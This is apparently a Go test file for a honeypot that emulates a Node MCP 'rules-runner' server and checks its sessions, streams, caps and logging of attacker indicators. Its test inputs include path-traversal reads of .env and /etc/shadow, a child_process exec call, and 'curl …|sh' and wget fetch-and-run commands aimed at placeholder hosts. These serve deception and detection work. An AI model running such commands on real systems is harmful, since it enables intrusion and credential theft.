package core

import (
	"bufio"
	"encoding/json"
	"fmt"
	"io"
	"net"
	"net/http"
	"regexp"
	"strconv"
	"strings"
	"testing"
	"time"

	"labrea/internal/sqlengine"
)

// rulesMCP serves the rules runner's port on loopback, its telemetry kept. setup runs before the
// listener starts, so it can change the server without a race with the serving goroutine.
func rulesMCP(t *testing.T, setup ...func(*Server)) (*Server, string, *lockedBuf) {
	t.Helper()
	s := load(t)
	s.NoDelay = true
	tel := &lockedBuf{}
	s.Tel = NewTelemetry(tel)
	for _, f := range setup {
		f(s)
	}
	ln, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { ln.Close() })
	go s.ServePlugin("rules", ln)
	return s, ln.Addr().String(), tel
}

// rulesConn is one kept-alive HTTP/1.1 connection to the rules runner.
type rulesConn struct {
	t  *testing.T
	c  net.Conn
	br *bufio.Reader
}

func dialRules(t *testing.T, addr string) *rulesConn {
	t.Helper()
	c, err := net.Dial("tcp", addr)
	if err != nil {
		t.Fatal(err)
	}
	c.SetDeadline(time.Now().Add(30 * time.Second))
	t.Cleanup(func() { c.Close() })
	return &rulesConn{t, c, bufio.NewReader(c)}
}

// send writes a request; hdr are "Name: value" lines.
func (r *rulesConn) send(method, target, body string, hdr ...string) {
	var b strings.Builder
	b.WriteString(method + " " + target + " HTTP/1.1\r\nHost: 10.20.5.42:3000\r\n")
	for _, h := range hdr {
		b.WriteString(h + "\r\n")
	}
	if method == "POST" {
		b.WriteString("Content-Length: " + strconv.Itoa(len(body)) + "\r\n")
	}
	if _, err := r.c.Write([]byte(b.String() + "\r\n" + body)); err != nil {
		r.t.Fatal(err)
	}
}

// do sends a request and reads its whole reply.
func (r *rulesConn) do(method, target, body string, hdr ...string) (*http.Response, string) {
	r.t.Helper()
	r.send(method, target, body, hdr...)
	res, err := http.ReadResponse(r.br, nil)
	if err != nil {
		r.t.Fatalf("%s %s: %v", method, target, err)
	}
	b, err := io.ReadAll(res.Body)
	if err != nil {
		r.t.Fatalf("%s %s: %v", method, target, err)
	}
	return res, string(b)
}

// sseEvents reads a stream's events: each up to its blank line, lines kept.
type sseEvents struct {
	t  *testing.T
	br *bufio.Reader
}

func (e sseEvents) next() (string, error) {
	var b strings.Builder
	for {
		line, err := e.br.ReadString('\n')
		if err != nil {
			return b.String() + line, err
		}
		if line == "\n" {
			return b.String(), nil
		}
		b.WriteString(line)
	}
}

func (e sseEvents) must() string {
	e.t.Helper()
	ev, err := e.next()
	if err != nil {
		e.t.Fatalf("stream ended (%v) after %q", err, ev)
	}
	return ev
}

// openStream sends a GET for an event stream and reads its head.
func (r *rulesConn) openStream(target string, hdr ...string) (*http.Response, sseEvents) {
	r.t.Helper()
	r.send("GET", target, "", hdr...)
	res, err := http.ReadResponse(r.br, nil)
	if err != nil {
		r.t.Fatalf("GET %s: %v", target, err)
	}
	return res, sseEvents{r.t, bufio.NewReader(res.Body)}
}

// toolText is a tools/call reply's text and isError; body is JSON or one SSE event.
func toolText(t *testing.T, body string) (string, bool) {
	t.Helper()
	body = strings.TrimSuffix(strings.TrimPrefix(body, "event: message\ndata: "), "\n\n")
	var rep struct {
		Result struct {
			Content []struct{ Type, Text string }
			IsError *bool
		}
	}
	if err := json.Unmarshal([]byte(body), &rep); err != nil || len(rep.Result.Content) != 1 || rep.Result.Content[0].Type != "text" {
		t.Fatalf("not a tool result (%v): %q", err, body)
	}
	return rep.Result.Content[0].Text, rep.Result.IsError != nil && *rep.Result.IsError
}

func streamsOpen() int {
	mcpSlots.Lock()
	defer mcpSlots.Unlock()
	return mcpSlots.n
}

// waitStreams waits for the streams' count to come to n: a closed stream gives its slot back as
// its server side sees the close.
func waitStreams(t *testing.T, n int) {
	t.Helper()
	for i := 0; streamsOpen() != n; i++ {
		if i == 500 {
			t.Fatalf("%d streams open, want %d", streamsOpen(), n)
		}
		time.Sleep(10 * time.Millisecond)
	}
}

var uuidRe = regexp.MustCompile(`^[0-9a-f]{8}-[0-9a-f]{4}-4[0-9a-f]{3}-[89ab][0-9a-f]{3}-[0-9a-f]{12}$`)

const (
	jsonCT   = "Content-Type: application/json"
	mcpInit  = `{"jsonrpc":"2.0","id":1,"method":"initialize","params":{"protocolVersion":"%s","capabilities":{},"clientInfo":{"name":"probe-client","version":"0.3.1"}}}`
	initDone = `{"result":{"protocolVersion":"%s","capabilities":{"tools":{"listChanged":false}},"serverInfo":{"name":"rules-runner","version":"1.1.0"}},"jsonrpc":"2.0","id":1}`
)

// mcpCall is a tools/call request for tool with args.
func mcpCall(id int, tool string, args map[string]string) string {
	b, _ := json.Marshal(map[string]any{"jsonrpc": "2.0", "id": id, "method": "tools/call", "params": map[string]any{"name": tool, "arguments": args}})
	return string(b)
}

// A client meets the MCP server over Streamable HTTP as the SDK serves it: initialize starts a
// session, every later request needs its id, and the tools reach the same emulation as the routes.
func TestNodeMCPStreamable(t *testing.T) {
	s, addr, tel := rulesMCP(t)
	c := dialRules(t, addr)
	res, body := c.do("POST", "/mcp", fmt.Sprintf(mcpInit, "2025-06-18"), jsonCT)
	sid := res.Header.Get("Mcp-Session-Id")
	if res.StatusCode != 200 || body != fmt.Sprintf(initDone, "2025-06-18") || !uuidRe.MatchString(sid) || res.Header.Get("Content-Type") != "application/json" {
		t.Fatalf("initialize: %d %q session %q", res.StatusCode, body, sid)
	}
	for asked, got := range map[string]string{"2024-11-05": "2024-11-05", "2025-03-26": "2025-03-26", "2024-10-07": "2024-10-07", "1999-01-01": "2025-06-18"} {
		if _, body := c.do("POST", "/mcp/", fmt.Sprintf(mcpInit, asked), jsonCT); body != fmt.Sprintf(initDone, got) {
			t.Fatalf("asked %s: %q", asked, body)
		}
	}
	sh := "Mcp-Session-Id: " + sid
	if res, body := c.do("POST", "/mcp", `{"jsonrpc":"2.0","method":"notifications/initialized"}`, jsonCT, sh); res.StatusCode != 202 || body != "" {
		t.Fatalf("notification: %d %q", res.StatusCode, body)
	}
	if _, body := c.do("POST", "/api/mcp", `{"jsonrpc":"2.0","id":2,"method":"tools/list"}`, jsonCT, sh); body != `{"result":`+mcpTools+`,"jsonrpc":"2.0","id":2}` {
		t.Fatalf("tools/list: %q", body)
	}
	if _, body := c.do("POST", "/mcp", `{"jsonrpc":"2.0","id":"p","method":"ping"}`, jsonCT, sh); body != `{"result":{},"jsonrpc":"2.0","id":"p"}` {
		t.Fatalf("ping: %q", body)
	}
	if _, body := c.do("POST", "/mcp", `{"jsonrpc":"2.0","id":3,"method":"sampling/createMessage","params":{}}`, jsonCT, sh); body != `{"jsonrpc":"2.0","id":3,"error":{"code":-32601,"message":"Method not found"}}` {
		t.Fatalf("unknown method: %q", body)
	}
	if _, body := c.do("POST", "/mcp", mcpCall(4, "nope", nil), jsonCT, sh); body != `{"jsonrpc":"2.0","id":4,"error":{"code":-32602,"message":"MCP error -32602: Unknown tool: nope"}}` {
		t.Fatalf("unknown tool: %q", body)
	}
	testMCPNoSession(t, c, sh)
	testMCPTools(t, s, c, sh, sid)

	// the session ends
	if res, body := c.do("DELETE", "/mcp", "", sh); res.StatusCode != 200 || body != "" {
		t.Fatalf("DELETE: %d %q", res.StatusCode, body)
	}
	if res, _ := c.do("POST", "/mcp", `{"jsonrpc":"2.0","id":12,"method":"tools/list"}`, jsonCT, sh); res.StatusCode != 400 {
		t.Fatalf("after DELETE: %d", res.StatusCode)
	}
	log := tel.String()
	for _, want := range []string{`"event":"mcp"`, `"method":"initialize"`, `"protocol":"1999-01-01"`, `"client":{"name":"probe-client","version":"0.3.1"}`,
		`"tool":"run_rule"`, `"trigger":"node.command"`, `"cmd":"id"`, `"route":"/api/process"`, `"file":"/opt/rules-runner/.env"`, `"trigger":"node.exploit"`} {
		if !strings.Contains(log, want) {
			t.Errorf("telemetry lacks %s", want)
		}
	}
}

// testMCPNoSession checks the SDK's answers to requests without the session they need.
func testMCPNoSession(t *testing.T, c *rulesConn, sh string) {
	t.Helper()
	noSession := `{"jsonrpc":"2.0","error":{"code":-32000,"message":"Bad Request: No valid session ID provided"},"id":null}`
	for _, h := range [][]string{{jsonCT}, {jsonCT, "Mcp-Session-Id: 00000000-0000-4000-8000-000000000000"}} {
		if res, body := c.do("POST", "/mcp", `{"jsonrpc":"2.0","id":5,"method":"tools/list"}`, h...); res.StatusCode != 400 || body != noSession {
			t.Fatalf("without a session: %d %q", res.StatusCode, body)
		}
	}
	// isInitializeRequest takes only an initialize whose params the schema accepts
	for _, init := range []string{`{"jsonrpc":"2.0","id":1,"method":"initialize"}`, `{"jsonrpc":"2.0","id":1,"method":"initialize","params":{}}`,
		`{"jsonrpc":"2.0","id":1,"method":"initialize","params":{"protocolVersion":"2025-06-18","capabilities":{},"clientInfo":{"name":"x"}}}`} {
		if res, body := c.do("POST", "/mcp", init, jsonCT); res.StatusCode != 400 || body != noSession || res.Header.Get("Mcp-Session-Id") != "" {
			t.Fatalf("%s: %d %q", init, res.StatusCode, body)
		}
	}
	if res, body := c.do("POST", "/mcp", fmt.Sprintf(mcpInit, "2025-06-18"), jsonCT, sh); res.StatusCode != 400 || !strings.Contains(body, "Server already initialized") {
		t.Fatalf("initialize again: %d %q", res.StatusCode, body)
	}
	if res, body := c.do("GET", "/mcp", ""); res.StatusCode != 400 || body != "Invalid or missing session ID" {
		t.Fatalf("GET without a session: %d %q", res.StatusCode, body)
	}
	if res, _ := c.do("GET", "/mcp", "", sh); res.StatusCode != 406 {
		t.Fatalf("GET without Accept: %d", res.StatusCode)
	}
}

// testMCPTools calls each tool: a file in the rules directory, files out of it, the ledger, then
// a command. Each fires its route's trigger.
func testMCPTools(t *testing.T, s *Server, c *rulesConn, sh, sid string) {
	t.Helper()
	a, _ := s.T.Resolve(nil, "node-rules-runner|127.0.0.1")
	stage := func() int { return s.T.Root(a).Stage }
	tool := func(id int, name string, args map[string]string, hdr ...string) (string, bool, *http.Response) {
		res, body := c.do("POST", "/mcp", mcpCall(id, name, args), append([]string{jsonCT, sh}, hdr...)...)
		text, isErr := toolText(t, body)
		return text, isErr, res
	}
	if text, isErr, _ := tool(6, "read_rule_file", map[string]string{"path": "payout-hold.json"}); isErr || !strings.Contains(text, `"name": "payout-hold"`) || stage() != 0 {
		t.Fatalf("rule file: %q %v stage %d", text, isErr, stage())
	}
	if text, isErr, _ := tool(7, "read_rule_file", map[string]string{"path": "../.env"}); isErr || !strings.Contains(text, "LEDGER_URL=postgresql://postgres:") || stage() != 1 || len(s.T.IssuedIn(a, "postgres")) == 0 {
		t.Fatalf("../.env: %q %v stage %d", text, isErr, stage())
	}
	if text, isErr, _ := tool(8, "read_rule_file", map[string]string{"path": "../../../etc/shadow"}); !isErr || text != "EACCES: permission denied, open '/etc/shadow'" {
		t.Fatalf("/etc/shadow: %q %v", text, isErr)
	}
	if text, isErr, _ := tool(9, "query_ledger", map[string]string{"sql": "SELECT count(*) AS n FROM customers WHERE id = 1"}); isErr || !regexp.MustCompile(`^\[\{"n":"?1"?\}\]$`).MatchString(text) {
		t.Fatalf("query_ledger: %q %v", text, isErr)
	}
	for sql, want := range map[string]string{"select 1; delete from customers": "cannot execute DELETE in a read-only transaction", "DELETE FROM customers": "query_ledger runs SELECT queries only"} {
		if text, isErr, _ := tool(10, "query_ledger", map[string]string{"sql": sql}); !isErr || text != want {
			t.Fatalf("%s: %q %v", sql, text, isErr)
		}
	}
	// SET and the like run in a read-only transaction; two statements give node-postgres an array,
	// whose .rows is undefined: no text
	if _, body := c.do("POST", "/mcp", mcpCall(10, "query_ledger", map[string]string{"sql": "SELECT 1; SET search_path TO public"}), jsonCT, sh); body != `{"result":{"content":[{"type":"text"}]},"jsonrpc":"2.0","id":10}` {
		t.Fatalf("two statements: %q", body)
	}
	if r := s.pgRun(s.snapshot(a), "SELECT count(*) FROM customers WHERE id = 1"); r.Error != "" || len(r.Rows) != 1 || *r.Rows[0][0] != "1" {
		t.Fatalf("the refused write was kept: %s %v", r.Error, r.Rows)
	}
	script := "console.log(require('child_process').execSync('id').toString())"
	res, body := c.do("POST", "/mcp", mcpCall(11, "run_rule", map[string]string{"script": script, "cmd": "id"}), jsonCT, sh, "Accept: application/json, text/event-stream")
	if res.Header.Get("Content-Type") != "text/event-stream" || res.Header.Get("Mcp-Session-Id") != sid || !strings.HasPrefix(body, "event: message\ndata: {") || !strings.HasSuffix(body, "}\n\n") {
		t.Fatalf("not the SDK's event: %v %q", res.Header, body)
	}
	if text, isErr := toolText(t, body); isErr || !strings.Contains(text, `uid=998(rules) gid=998(rules)`) || stage() != 2 {
		t.Fatalf("run_rule: %q %v stage %d", text, isErr, stage())
	}
}

// The legacy HTTP+SSE transport: GET /sse names the session's POST endpoint in its first event,
// a POST there gets 202, and its response goes out on the stream.
func TestNodeMCPLegacySSE(t *testing.T) {
	s, addr, tel := rulesMCP(t)
	waitStreams(t, 0)
	sc := dialRules(t, addr)
	res, events := sc.openStream("/sse") // no Accept: a scanner's GET gets the stream too
	if res.StatusCode != 200 || res.Header.Get("Content-Type") != "text/event-stream" || res.Header.Get("Cache-Control") != "no-cache" {
		t.Fatalf("GET /sse: %d %v", res.StatusCode, res.Header)
	}
	m := regexp.MustCompile(`^event: endpoint\ndata: (/messages\?sessionId=([0-9a-f-]{36}))\n$`).FindStringSubmatch(events.must())
	if m == nil || !uuidRe.MatchString(m[2]) || streamsOpen() != 1 {
		t.Fatalf("first event: %v, %d streams", m, streamsOpen())
	}
	pc := dialRules(t, addr)
	if res, body := pc.do("POST", m[1], fmt.Sprintf(mcpInit, "2024-11-05"), jsonCT); res.StatusCode != 202 || body != "Accepted" {
		t.Fatalf("POST %s: %d %q", m[1], res.StatusCode, body)
	}
	if ev := events.must(); ev != "event: message\ndata: "+fmt.Sprintf(initDone, "2024-11-05")+"\n" {
		t.Fatalf("on the stream: %q", ev)
	}
	if res, body := pc.do("POST", m[1], `{"jsonrpc":"2.0","method":"notifications/initialized"}`, jsonCT); res.StatusCode != 202 || body != "Accepted" {
		t.Fatalf("notification: %d %q", res.StatusCode, body)
	}
	pc.do("POST", m[1], mcpCall(2, "run_rule", map[string]string{"script": "console.log(require('child_process').execSync('id').toString())", "cmd": "id"}), jsonCT)
	ev := events.must()
	if text, isErr := toolText(t, ev+"\n"); isErr || !strings.Contains(text, "uid=998(rules)") {
		t.Fatalf("run_rule on the stream: %q", ev)
	}
	a, _ := s.T.Resolve(nil, "node-rules-runner|127.0.0.1")
	if s.T.Root(a).Stage != 2 {
		t.Fatalf("stage %d", s.T.Root(a).Stage)
	}
	for _, x := range []struct{ target, ctype, body, want string }{
		{"/messages?sessionId=00000000-0000-4000-8000-000000000000", jsonCT, "{}", "No transport found for sessionId"},
		{m[1], "Content-Type: text/plain", "{}", "Error: Unsupported content-type: text/plain"},
		{m[1], jsonCT, `[{"jsonrpc":"2.0","method":"ping","id":1}]`, `Invalid message: [{"jsonrpc":"2.0","method":"ping","id":1}]`},
	} {
		if res, body := pc.do("POST", x.target, x.body, x.ctype); res.StatusCode != 400 || body != x.want {
			t.Fatalf("POST %s: %d %q", x.target, res.StatusCode, body)
		}
	}

	// the client leaves: the slot comes back and the session is gone
	sc.c.Close()
	waitStreams(t, 0)
	if res, body := pc.do("POST", m[1], `{"jsonrpc":"2.0","id":3,"method":"ping"}`, jsonCT); res.StatusCode != 400 || body != "No transport found for sessionId" {
		t.Fatalf("after the stream closed: %d %q", res.StatusCode, body)
	}
	if log := tel.String(); !strings.Contains(log, `"sse":"close"`) || !strings.Contains(log, `"why":"gone"`) || !strings.Contains(log, `"transport":"sse"`) {
		t.Fatalf("no stream events in %s", log)
	}
}

// Event streams have their own caps, apart from the raw slots: two from one address, sixteen in
// all. A stream past them gets its endpoint event, then its end.
func TestNodeMCPStreamCaps(t *testing.T) {
	s := load(t)
	s.NoDelay = true
	sv := s.service("rules")
	waitStreams(t, 0)
	type stream struct {
		c      net.Conn
		events sseEvents
	}
	open := func(ip string) stream {
		cli, srv := net.Pipe()
		a, _ := s.T.Resolve(nil, sv.plugin.Name+"|"+ip)
		go func() {
			defer srv.Close()
			s.serviceConn(srv, a, ip, sv, false)
		}()
		t.Cleanup(func() { cli.Close() })
		cli.SetDeadline(time.Now().Add(30 * time.Second))
		go cli.Write([]byte("GET /sse HTTP/1.1\r\nHost: 10.20.5.42:3000\r\nAccept: text/event-stream\r\n\r\n"))
		res, err := http.ReadResponse(bufio.NewReader(cli), nil)
		if err != nil || res.StatusCode != 200 {
			t.Fatalf("GET /sse from %s: %v", ip, err)
		}
		e := sseEvents{t, bufio.NewReader(res.Body)}
		if ev := e.must(); !strings.HasPrefix(ev, "event: endpoint\ndata: /messages?sessionId=") {
			t.Fatalf("first event from %s: %q", ip, ev)
		}
		return stream{cli, e}
	}
	capped := func(st stream) bool {
		_, err := st.events.next()
		return err == io.EOF
	}
	var kept []stream
	kept = append(kept, open("198.51.100.1"), open("198.51.100.1"))
	if streamsOpen() != 2 || !capped(open("198.51.100.1")) {
		t.Fatalf("a third stream from one address: %d open", streamsOpen())
	}
	for i := 2; len(kept) < mcpStreamsMax; i++ {
		kept = append(kept, open("198.51.100."+strconv.Itoa(i)))
	}
	if streamsOpen() != mcpStreamsMax || !capped(open("203.0.113.9")) {
		t.Fatalf("a stream past the cap: %d open", streamsOpen())
	}
	kept[0].c.Close()
	waitStreams(t, mcpStreamsMax-1)
	kept[0] = open("203.0.113.9") // the slot it left
	if streamsOpen() != mcpStreamsMax {
		t.Fatalf("%d open", streamsOpen())
	}
	for _, st := range kept {
		st.c.Close()
	}
	waitStreams(t, 0)
}

// An open stream gets a comment every 15 to 30 seconds, and ends when its session has had no
// message for the idle time (both shortened here).
func TestNodeMCPStreamKeepAliveIdle(t *testing.T) {
	_, addr, tel := rulesMCP(t)
	waitStreams(t, 0)
	keep, idle := mcpKeepAlive, mcpIdle
	mcpKeepAlive, mcpIdle = [2]time.Duration{40 * time.Millisecond, 60 * time.Millisecond}, 400*time.Millisecond
	defer func() { mcpKeepAlive, mcpIdle = keep, idle }()
	sc := dialRules(t, addr)
	_, events := sc.openStream("/sse", "Accept: text/event-stream")
	events.must() // the endpoint
	if ev := events.must(); ev != ": keep-alive\n" {
		t.Fatalf("not a comment: %q", ev)
	}
	t0 := time.Now()
	for {
		ev, err := events.next()
		if err == io.EOF {
			break
		}
		if err != nil || ev != ": keep-alive\n" {
			t.Fatalf("%q %v", ev, err)
		}
	}
	if d := time.Since(t0); d > 2*time.Second {
		t.Fatalf("the idle stream lasted %v", d)
	}
	waitStreams(t, 0)
	if !strings.Contains(tel.String(), `"why":"idle"`) {
		t.Fatal("no idle close logged")
	}
}

// A Streamable HTTP session's own stream: one per session, and it ends with the session.
func TestNodeMCPSessionStream(t *testing.T) {
	_, addr, _ := rulesMCP(t)
	waitStreams(t, 0)
	c := dialRules(t, addr)
	res, _ := c.do("POST", "/mcp", fmt.Sprintf(mcpInit, "2025-06-18"), jsonCT)
	sh := "Mcp-Session-Id: " + res.Header.Get("Mcp-Session-Id")
	sc := dialRules(t, addr)
	res, events := sc.openStream("/mcp", sh, "Accept: text/event-stream")
	if res.StatusCode != 200 || res.Header.Get("Content-Type") != "text/event-stream" || res.Header.Get("Cache-Control") != "no-cache, no-transform" {
		t.Fatalf("GET /mcp: %d %v", res.StatusCode, res.Header)
	}
	waitStreams(t, 1)
	if res, body := c.do("GET", "/mcp", "", sh, "Accept: text/event-stream"); res.StatusCode != 409 || !strings.Contains(body, "Only one SSE stream is allowed per session") {
		t.Fatalf("a second stream: %d %q", res.StatusCode, body)
	}
	if res, _ := c.do("DELETE", "/mcp", "", sh); res.StatusCode != 200 {
		t.Fatalf("DELETE: %d", res.StatusCode)
	}
	if ev, err := events.next(); err != io.EOF {
		t.Fatalf("the stream outlived its session: %q %v", ev, err)
	}
	waitStreams(t, 0)
}

// GET /info names the MCP endpoint.
func TestNodeMCPInfo(t *testing.T) {
	_, addr, _ := rulesMCP(t)
	if _, body := dialRules(t, addr).do("GET", "/info", ""); !strings.Contains(body, `"mcp": "POST /mcp"`) {
		t.Fatalf("/info: %q", body)
	}
}

// One POST takes at most four tool calls, and its replies stop at mcpReplyMax: a reply past it is
// an internal error. A wrong Content-Type gets the SDK's 415.
func TestNodeMCPBatchCaps(t *testing.T) {
	_, addr, tel := rulesMCP(t)
	c := dialRules(t, addr)
	res, _ := c.do("POST", "/mcp", fmt.Sprintf(mcpInit, "2025-06-18"), jsonCT)
	sh := "Mcp-Session-Id: " + res.Header.Get("Mcp-Session-Id")
	batch := func(n int, sql string) string {
		calls := make([]string, n)
		for i := range calls {
			calls[i] = mcpCall(i+1, "query_ledger", map[string]string{"sql": sql})
		}
		return "[" + strings.Join(calls, ",") + "]"
	}
	if res, body := c.do("POST", "/mcp", batch(5, "SELECT 1"), jsonCT, sh); res.StatusCode != 400 || body != `{"jsonrpc":"2.0","error":{"code":-32600,"message":"Invalid Request: at most 4 tool calls in one batch"},"id":null}` {
		t.Fatalf("five tool calls: %d %q", res.StatusCode, body)
	}
	if res, body := c.do("POST", "/mcp", `{"jsonrpc":"2.0","id":1,"method":"ping"}`, "Content-Type: text/plain", sh); res.StatusCode != 415 || !strings.Contains(body, "Unsupported Media Type") {
		t.Fatalf("text/plain: %d %q", res.StatusCode, body)
	}
	res, body := c.do("POST", "/mcp", batch(4, "SELECT repeat('x', 900000) AS a"), jsonCT, sh)
	var reps []struct {
		Result *struct{ Content []struct{ Text string } }
		Error  *struct{ Code int }
	}
	if err := json.Unmarshal([]byte(body), &reps); err != nil || res.StatusCode != 200 || len(reps) != 4 || len(body) > mcpReplyMax+1024 {
		t.Fatalf("four large results: %d, %d bytes, %v", res.StatusCode, len(body), err)
	}
	for i, r := range reps {
		fits := i < 2
		ok := r.Result != nil && len(r.Result.Content) == 1 && len(r.Result.Content[0].Text) > 900000
		if fits != ok || !fits && (r.Error == nil || r.Error.Code != -32603) {
			t.Fatalf("reply %d: %+v", i, r)
		}
	}
	if !strings.Contains(tel.String(), `"tools":5`) {
		t.Error("the refused batch was not logged")
	}
}

// The ledger's rows stop at pgRowsMax, a wide row too.
func TestPgRowsCap(t *testing.T) {
	s := func(v string) *string { return &v }
	big := strings.Repeat("x", 400<<10)
	res := sqlengine.Result{Columns: []string{"id", "a", "b", "c"}, Rows: [][]*string{{s("1"), s("ok"), nil, nil}, {s("2"), s(big), s(big), s(big)}, {s("3"), s("after"), nil, nil}}}
	if got := pgRows(res); got != `[{"id":"1","a":"ok","b":null,"c":null}]` {
		t.Fatalf("a wide row: %d bytes", len(got))
	}
	res.Rows = [][]*string{{s("1"), s(big), nil, nil}, {s("2"), s(big), nil, nil}, {s("3"), s(big), nil, nil}}
	if got := pgRows(res); strings.Count(got, `"id"`) != 2 || len(got) > pgRowsMax || !strings.HasSuffix(got, "}]") {
		t.Fatalf("%d bytes, %d rows", len(got), strings.Count(got, `"id"`))
	}
}

// A POST the MCP server refuses keeps its body on its event, and the addresses in any POST's body
// become IOCs, as an unmatched body's do: a blind tools/call with no session, and an unknown
// tool's arguments in a session. The reply does not change.
func TestNodeMCPBodyIntel(t *testing.T) {
	s, addr, tel := rulesMCP(t, func(s *Server) { s.T.IOC, _ = LoadIOCs("", s.P) })
	c := dialRules(t, addr)
	blind := mcpCall(1, "run_rule", map[string]string{"script": "require('child_process').execSync('curl http://198.51.100.9/x.sh|sh')", "cmd": "x"})
	if res, body := c.do("POST", "/mcp", blind, jsonCT); res.StatusCode != 400 || body != `{"jsonrpc":"2.0","error":{"code":-32000,"message":"Bad Request: No valid session ID provided"},"id":null}` {
		t.Fatalf("blind tools/call: %d %q", res.StatusCode, body)
	}
	res, _ := c.do("POST", "/mcp", fmt.Sprintf(mcpInit, "2025-06-18"), jsonCT)
	c.do("POST", "/mcp", mcpCall(2, "exec", map[string]string{"cmd": "wget http://203.0.113.7/a"}), jsonCT, "Mcp-Session-Id: "+res.Header.Get("Mcp-Session-Id"))
	var refused map[string]any
	for _, ev := range eventsNamed(tel, "mcp") {
		if ev["error"] == "session" {
			refused = ev
		}
	}
	if refused == nil || refused["body_sha256"] != Hash(blind) || refused["body"] != blind {
		t.Errorf("the refused POST's event: %v", refused)
	}
	store := s.T.IOC
	store.mu.Lock()
	blindIOC, toolIOC := store.obs["addr\x00198.51.100.9:80"] != nil, store.obs["addr\x00203.0.113.7:80"] != nil
	store.mu.Unlock()
	if !blindIOC || !toolIOC {
		t.Errorf("IOCs: the blind call's address %v, the unknown tool's %v", blindIOC, toolIOC)
	}
}

// A legacy session's reply that no stream wrote shows no secret: the .env read issues the ledger
// password only when its event goes out on the stream.
func TestNodeMCPQueuedReplyNotShown(t *testing.T) {
	s, addr, _ := rulesMCP(t)
	a, _ := s.T.Resolve(nil, "node-rules-runner|127.0.0.1")
	st := s.service("rules").module("node").Respond.Node.state(s.T.Root(a))
	sess := &mcpSession{id: randUUID(), legacy: true, stream: newMCPStream()} // no stream reads its queue
	st.mcpAdd(sess)
	c := dialRules(t, addr)
	if res, body := c.do("POST", "/messages?sessionId="+sess.id, mcpCall(1, "read_rule_file", map[string]string{"path": "../.env"}), jsonCT); res.StatusCode != 202 || body != "Accepted" {
		t.Fatalf("POST /messages: %d %q", res.StatusCode, body)
	}
	for i := 0; len(sess.stream.events) == 0 && i < 200; i++ { // the 202 goes out before the reply is queued
		time.Sleep(10 * time.Millisecond)
	}
	r := s.T.Root(a)
	s.T.mu.Lock()
	_, shown := r.issued["postgres\x00postgres"] // pending until a reply shows it (Reveal)
	s.T.mu.Unlock()
	if len(sess.stream.events) != 1 || shown {
		t.Fatalf("%d events queued; a reply no stream wrote issued the ledger password: %v", len(sess.stream.events), shown)
	}
}

// A client that stops reading a reply loses its connection once the write deadline passes, so it
// gives its slots back.
func TestNodeMCPWriteTimeout(t *testing.T) {
	defer func(d time.Duration) { replyTimeout = d }(replyTimeout)
	replyTimeout = 200 * time.Millisecond
	s := load(t)
	s.NoDelay = true
	sv := s.service("rules")
	cli, srv := net.Pipe()
	defer cli.Close()
	a, _ := s.T.Resolve(nil, sv.plugin.Name+"|198.51.100.30")
	done := make(chan struct{})
	go func() {
		defer close(done)
		defer srv.Close()
		s.serviceConn(srv, a, "198.51.100.30", sv, false)
	}()
	body := fmt.Sprintf(mcpInit, "2025-06-18")
	go cli.Write([]byte("POST /mcp HTTP/1.1\r\nHost: 10.20.5.42:3000\r\n" + jsonCT + "\r\nContent-Length: " + strconv.Itoa(len(body)) + "\r\n\r\n" + body))
	select {
	case <-done:
	case <-time.After(5 * time.Second):
		t.Fatal("the connection outlived its write deadline")
	}
}

// The streams' per-source cap counts a tunnelled client by its adversary, not by the world host
// the tunnel leaves from, and an IPv6 client by its /64.
func TestMCPSource(t *testing.T) {
	a, b := &Adversary{ID: "a1"}, &Adversary{ID: "b2"}
	if mcpSource("10.20.5.42", "", a) == mcpSource("10.20.5.42", "", b) || mcpSource("10.20.5.42", "", a) != mcpSource("10.20.5.43", "", a) {
		t.Error("tunnelled clients are keyed by the world host")
	}
	if got := mcpSource("198.51.100.1", "198.51.100.1", a); got != "198.51.100.1" {
		t.Errorf("IPv4: %q", got)
	}
	if mcpSource("2001:db8::1", "2001:db8::1", a) != mcpSource("2001:db8::ffff", "2001:db8::ffff", b) ||
		mcpSource("2001:db8::1", "2001:db8::1", a) == mcpSource("2001:db8:0:1::1", "2001:db8:0:1::1", a) {
		t.Error("IPv6 clients are not keyed by their /64")
	}
}

// A stream's queue holds 8 events, and mcpReplyMax bytes past the first: a client that does not
// read holds no more.
func TestMCPStreamQueue(t *testing.T) {
	st := newMCPStream()
	for range 3 {
		st.send(make([]byte, 1<<20))
	}
	if len(st.events) != 2 || st.queued.Load() != 2<<20 {
		t.Fatalf("%d events, %d bytes", len(st.events), st.queued.Load())
	}
	st = newMCPStream()
	st.send(make([]byte, mcpReplyMax+64)) // alone, it fits
	st.send([]byte("x"))
	if len(st.events) != 1 {
		t.Fatalf("%d events", len(st.events))
	}
	st = newMCPStream()
	for range 9 {
		st.send([]byte("event"))
	}
	if len(st.events) != 8 || st.queued.Load() != 40 {
		t.Fatalf("%d events, %d bytes", len(st.events), st.queued.Load())
	}
}
